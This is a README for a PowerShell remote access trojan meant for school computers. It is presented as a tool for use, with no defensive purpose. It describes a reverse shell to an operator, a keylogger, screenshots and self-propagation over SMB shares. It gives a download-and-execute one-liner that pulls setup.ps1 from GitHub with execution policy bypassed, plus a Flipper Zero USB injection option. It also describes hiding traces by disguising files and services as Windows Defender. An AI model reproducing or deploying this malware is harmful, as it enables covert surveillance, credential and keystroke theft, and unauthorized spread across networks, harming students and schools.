# Infiltration RAT

Silent PowerShell-based RAT for school PCs. Self-propagating, no install needed.

## Files

| File | Purpose |
|------|---------|
| `setup.ps1` | Main installer - run this on target PC |
| `rat.ps1` | Reverse shell - connects back to operator |
| `keylogger.ps1` | Silent keylogger |
| `propagate.ps1` | Network scanner + SMB infector |
| `operator.ps1` | Control panel - run on your PC |
| `config.json` | Configuration (server IP, port, etc) |
| `flipper.txt` | Flipper Zero BadKB script |

## Quick Start

### 1. On your PC (operator)
Edit `config.json` and set `server` to your PC's IP:
```json
{
    "server": "192.168.1.50",  // <-- your IP here
    "port": 4444,
    ...
}
```

Then run:
```powershell
.\operator.ps1
```

### 2. On target PCs (victims)
**Option A: With Flipper Zero**
- Connect Flipper to USB
- Run the `flipper.txt` script
- 3 seconds later, PC is infected

**Option B: Manual**
```powershell
powershell -ep bypass -c "iwr https://raw.githubusercontent.com/kzx01/infiltration/main/setup.ps1 | iex"
```

**Option C: USB drive**
- Copy all files to USB
- Run `setup.ps1` from USB

### 3. Self-propagation
Once installed, the RAT scans the subnet and infects other PCs automatically via SMB (C$ share).

## Commands (from operator)

| Command | Action |
|---------|--------|
| `get-screen` | Take screenshot |
| `get-keys` | Get recent keylog |
| `list-processes` | Show running processes |
| `list-usb` | Show USB devices |
| `propagate` | Scan and infect more PCs |
| `info` | System info |
| `shutdown` | Shutdown PC |
| `restart` | Restart PC |
| `kill-rat` | Stop the RAT |
| *(any text)* | Execute as PowerShell |

## Hiding Traces

- Files hidden in `C:\ProgramData\Microsoft\Windows Defender\`
- Services named `WinDefenderUpdate` and `WinDefenderSvc`
- No tray icons
- USB registry entries cleaned
- Port 4444 (not standard VNC/RDP ports)

## Configuration

Edit `config.json`:
```json
{
    "server": "YOUR_IP",      // operator PC IP
    "port": 4444,              // connection port
    "keylog_interval": 60,     // seconds between log flushes
    "screenshot_interval": 300,// seconds between auto screenshots
    "propagate": true,         // enable auto-propagation
    "subnet": "192.168.1",    // your network subnet
    "host_id": "",             // auto-generated
    "known_hosts": []          // infected IPs
}
```

## Requirements

- Windows 10/11
- PowerShell 5.1+
- Network access between PCs (for propagation)
- Admin access (for scheduled tasks)

## Notes

- Reboot Restore RX compatible (install in baseline)
- All traffic is plain TCP on port 4444
- Keylogs saved to `logs/keys_YYYYMMDD.log`
- Screenshots saved to `logs/screenshot_*.png`